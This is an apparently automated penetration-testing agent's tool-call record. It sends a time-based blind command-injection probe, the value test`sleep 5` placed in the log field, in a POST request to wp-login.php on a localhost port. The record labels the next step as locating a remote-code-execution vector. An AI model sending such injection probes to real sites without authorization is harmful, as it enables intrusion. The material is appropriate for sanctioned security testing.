# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对wp-login.php的log参数发送sleep 5盲注payload检测时间延迟

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 通过响应时间差异判断log参数是否存在盲注","directly_call_identifier":"cmdi_time_blind_wp_login_log","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: wordpress_test_cookie=WP+Cookie+check","method":"POST","post-params":"log=test%60sleep+5%60\u0026pwd=x\u0026wp-submit=Acceder\u0026redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F\u0026testcookie=1","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32798/wp-login.php"},"human_readable_thought":"对wp-login.php的log参数发送sleep 5盲注payload检测时间延迟","next_movements":[{"id":"locate_rce_vector","op":"doing"}]}
```

